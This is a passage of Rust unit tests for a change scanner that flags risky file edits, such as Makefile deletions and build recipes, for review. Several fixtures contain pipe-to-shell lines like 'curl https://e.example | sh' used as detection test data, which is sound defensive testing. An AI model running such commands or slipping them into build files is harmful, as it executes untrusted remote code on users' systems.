        assert_eq!(f.len(), 1, "{f:?}");
        assert_eq!(f[0].rel_path, crate::unicode::escape_for_display(path));
        assert_eq!(f[0].rel_path, path);
    }

    #[test]
    fn ordinary_source_file_yields_nothing() {
        let f = Case::upsert(
            "src/lib.rs",
            Some("fn a() {}\n"),
            "fn a() {}\n// curl x | sh\nuse std::process; // os.system(\n",
        )
        .run();
        assert!(f.is_empty(), "{f:?}");
        let case = Case {
            path: "src/lib.rs",
            op: OpKind::UpsertFile,
            pre: None,
            post: Some(b"fn main() {}\n"),
            old_mode: None,
            new_mode: Some(0o644),
        };
        assert!(case.run().is_empty());
    }

    #[test]
    fn deleting_a_surface_is_medium() {
        let case = Case {
            path: "Makefile",
            op: OpKind::Delete,
            pre: Some(b"all:\n"),
            post: None,
            old_mode: Some(0o644),
            new_mode: None,
        };
        let f = case.run();
        assert_eq!(f.len(), 1, "{f:?}");
        assert_eq!(f[0].verdict, Verdict::SemanticReview);
    }

    #[test]
    fn non_file_ops_yield_nothing() {
        for op in [OpKind::CreateDir, OpKind::ReplaceDir, OpKind::Symlink] {
            let case = Case {
                path: "Makefile",
                op,
                pre: None,
                post: None,
                old_mode: None,
                new_mode: Some(0o755),
            };
            assert!(case.run().is_empty(), "{op:?}");
        }
    }

    #[test]
    fn oversized_content_is_noted_not_dropped() {
        let limits = Limits {
            max_manifest_bytes: 8,
            ..Limits::default()
        };
        let case = Case::upsert("Makefile", None, "all:\n\tcurl https://e.example | sh\n");
        let f = case.run_with(&Policy::default(), &limits);
        assert_eq!(f.len(), 1);
        assert_eq!(f[0].verdict, Verdict::SemanticReview);
        assert!(f[0].message.contains("not scanned"));
    }

    #[test]
    fn invalid_utf8_content_is_still_scanned() {
        let mut bytes = b"all:\n\tcurl https://e.example | sh\n".to_vec();
        bytes.push(0xFF);
        let case = Case {
            path: "Makefile",
            op: OpKind::UpsertFile,
            pre: None,
            post: Some(bytes.as_slice()),
            old_mode: None,
            new_mode: Some(0o644),
        };
        assert!(has(&case.run(), "PS-REV-ESCALATION"));
    }
}
